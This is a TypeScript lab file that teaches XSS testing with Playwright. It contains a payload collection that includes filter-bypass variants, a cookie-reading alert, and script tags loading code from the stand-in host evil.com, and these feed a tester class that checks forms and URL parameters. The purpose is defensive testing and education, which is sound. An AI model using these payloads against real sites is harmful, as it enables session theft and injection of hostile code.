/**
 * Lab 1143: XSS (Cross-Site Scripting) Testing with Playwright
 *
 * CONCEPT:
 * XSS attacks inject malicious scripts into web pages viewed by other users.
 * Testing for XSS vulnerabilities ensures your application properly sanitizes
 * user input and encodes output.
 *
 * BULLET POINTS:
 * - Reflected XSS: Script in URL/request reflected in response
 * - Stored XSS: Script stored in database, served to other users
 * - DOM-based XSS: Script manipulates DOM directly
 * - Input sanitization: Remove/escape dangerous characters
 * - Output encoding: Encode data before rendering
 *
 * EXAMPLES:
 * - Test form inputs with script tags
 * - Test URL parameters for reflection
 * - Test rich text editors for XSS
 */

import { test, expect, Page } from '@playwright/test';

// ============================================
// 1. XSS Payload Collection
// ============================================

const XSS_PAYLOADS = {
  // Basic script injection
  basic: [
    '<script>alert("XSS")</script>',
    '<script>alert(document.cookie)</script>',
    '<script src="https://evil.com/xss.js"></script>',
  ],

  // Event handler injection
  eventHandlers: [
    '<img src=x onerror=alert("XSS")>',
    '<svg onload=alert("XSS")>',
    '<body onload=alert("XSS")>',
    '<input onfocus=alert("XSS") autofocus>',
    '<marquee onstart=alert("XSS")>',
    '<video><source onerror=alert("XSS")>',
  ],

  // Attribute injection
  attributes: [
    '" onclick="alert(\'XSS\')"',
    "' onclick='alert(\"XSS\")'",
    '" onmouseover="alert(\'XSS\')"',
    '"><script>alert("XSS")</script>',
  ],

  // JavaScript protocol
  jsProtocol: [
    'javascript:alert("XSS")',
    'javascript:alert(document.domain)',
    'data:text/html,<script>alert("XSS")</script>',
  ],

  // Encoding bypass
  encoded: [
    '&#60;script&#62;alert("XSS")&#60;/script&#62;',
    '%3Cscript%3Ealert("XSS")%3C/script%3E',
    '\\x3cscript\\x3ealert("XSS")\\x3c/script\\x3e',
  ],

  // Filter bypass
  filterBypass: [
    '<ScRiPt>alert("XSS")</ScRiPt>',
    '<scr<script>ipt>alert("XSS")</scr</script>ipt>',
    '<script/src="https://evil.com/xss.js">',
    '<<script>script>alert("XSS")<</script>/script>',
  ],
};

// ============================================
// 2. XSS Tester Class
// ============================================

interface XSSTestResult {
  payload: string;
  inputField: string;
  vulnerable: boolean;
  evidence?: string;
}

class XSSTester {
  private page: Page;
  private results: XSSTestResult[] = [];

  constructor(page: Page) {
    this.page = page;
  }

  // Test a single input field for XSS
  async testInputField(
    selector: string,
    submitSelector?: string
  ): Promise<XSSTestResult[]> {
    const fieldResults: XSSTestResult[] = [];

    // Get all payloads
    const allPayloads = [
      ...XSS_PAYLOADS.basic,
      ...XSS_PAYLOADS.eventHandlers,
      ...XSS_PAYLOADS.attributes,
    ];

    for (const payload of allPayloads) {
      const result = await this.testPayload(selector, payload, submitSelector);
      fieldResults.push(result);
      this.results.push(result);

      if (result.vulnerable) {
        console.log(`🚨 XSS VULNERABLE: ${selector} with payload: ${payload}`);
      }
    }

    return fieldResults;
  }

  // Test a specific payload
  private async testPayload(
    selector: string,
    payload: string,
    submitSelector?: string
  ): Promise<XSSTestResult> {
    try {
      // Clear and fill the input
      await this.page.locator(selector).clear();
      await this.page.locator(selector).fill(payload);

      // Submit if selector provided
      if (submitSelector) {
        await this.page.locator(submitSelector).click();
        await this.page.waitForLoadState('networkidle');
      }

      // Check if payload was executed or reflected unsanitized
      const vulnerable = await this.checkForXSS(payload);

      return {
        payload,
        inputField: selector,
        vulnerable,
        evidence: vulnerable ? await this.getEvidence(payload) : undefined,
      };
    } catch (error: any) {
      return {
        payload,
        inputField: selector,
        vulnerable: false,
      };
    }
  }

  // Check if XSS payload was executed
  private async checkForXSS(payload: string): Promise<boolean> {
    // Method 1: Check if script tag exists in DOM
    const scriptInDom = await this.page.evaluate((p) => {
      return document.body.innerHTML.includes(p);
    }, payload);

    if (scriptInDom) return true;

    // Method 2: Check for alert dialog (if payload uses alert)
    // This would require dialog handling setup

    // Method 3: Check if payload is reflected in page source
    const pageContent = await this.page.content();
    if (pageContent.includes(payload)) return true;

    // Method 4: Check for event handlers in DOM
    const hasEventHandler = await this.page.evaluate(() => {
      const elements = document.querySelectorAll('*');
      for (const el of elements) {
        for (const attr of el.attributes) {
          if (attr.name.startsWith('on')) {
            return true;
          }
        }
      }
      return false;
    });

    return hasEventHandler;
  }

  // Get evidence of vulnerability
  private async getEvidence(payload: string): Promise<string> {
    const pageContent = await this.page.content();
    const index = pageContent.indexOf(payload);
    if (index !== -1) {
      return pageContent.substring(
        Math.max(0, index - 50),
        Math.min(pageContent.length, index + payload.length + 50)
      );
    }
    return 'Payload reflected in page';
  }

  // Test URL parameters for reflected XSS
  async testUrlParameter(
    baseUrl: string,
    paramName: string
  ): Promise<XSSTestResult[]> {
    const results: XSSTestResult[] = [];

    for (const payload of XSS_PAYLOADS.basic) {
      const testUrl = `${baseUrl}?${paramName}=${encodeURIComponent(payload)}`;

      await this.page.goto(testUrl);

      const vulnerable = await this.checkForXSS(payload);

      results.push({
        payload,
        inputField: `URL param: ${paramName}`,
        vulnerable,
        evidence: vulnerable ? await this.getEvidence(payload) : undefined,
      });

      if (vulnerable) {
        console.log(`🚨 Reflected XSS in URL param ${paramName}`);
      }
    }

    return results;
  }

  // Generate report
  getReport(): { total: number; vulnerable: number; results: XSSTestResult[] } {
    const vulnerable = this.results.filter(r => r.vulnerable).length;
    return {
      total: this.results.length,
      vulnerable,
      results: this.results,
    };
  }
}

// ============================================
// 3. Playwright Test Examples
// ============================================

test.describe('XSS Security Tests', () => {
  test('search input should sanitize XSS payloads', async ({ page }) => {
    await page.goto('https://example.com/search');

    const tester = new XSSTester(page);
    const results = await tester.testInputField(
      'input[name="q"]',
      'button[type="submit"]'
    );

    const vulnerabilities = results.filter(r => r.vulnerable);
    expect(vulnerabilities).toHaveLength(0);
  });

  test('comment form should prevent stored XSS', async ({ page }) => {
    await page.goto('https://example.com/blog/post/1');

    const tester = new XSSTester(page);

    // Test comment input
    await tester.testInputField(
      'textarea[name="comment"]',
      'button[type="submit"]'
    );

    // Reload page to check if XSS is stored
    await page.reload();

    // Verify no scripts executed
    const hasXSS = await page.evaluate(() => {
      return document.body.innerHTML.includes('<script>');
    });

    expect(hasXSS).toBe(false);
  });

  test('URL parameters should not reflect XSS', async ({ page }) => {
    const tester = new XSSTester(page);

    const results = await tester.testUrlParameter(
      'https://example.com/search',
      'query'
    );

    const report = tester.getReport();
    console.log(`Tested ${report.total} payloads, ${report.vulnerable} vulnerable`);

    expect(report.vulnerable).toBe(0);
  });
});

/**
 * EXERCISE:
 * 1. Test all input fields in your application
 * 2. Add DOM-based XSS detection
 * 3. Test rich text editors (CKEditor, TinyMCE)
 * 4. Create a comprehensive XSS test suite
 * 5. Integrate with CI/CD security scanning
 */

/**
 * CODING QUESTIONS & SOLUTIONS:
 *
 * Q1: What's the difference between reflected and stored XSS?
 * A1: Reflected XSS is in the immediate response (URL params).
 *     Stored XSS is saved in database and served to other users.
 *
 * Q2: How do you prevent XSS?
 * A2: Input validation, output encoding, Content Security Policy (CSP),
 *     HttpOnly cookies, and using frameworks that auto-escape.
 */

/**
 * LEARNING:
 * - XSS is one of the most common web vulnerabilities
 * - Test all user inputs and URL parameters
 * - Check both reflection and storage of payloads
 * - Use Content Security Policy as defense in depth
 *
 * ONE LINER:
 * "XSS testing: Inject scripts before attackers do."
 */

export { XSSTester, XSS_PAYLOADS, XSSTestResult };
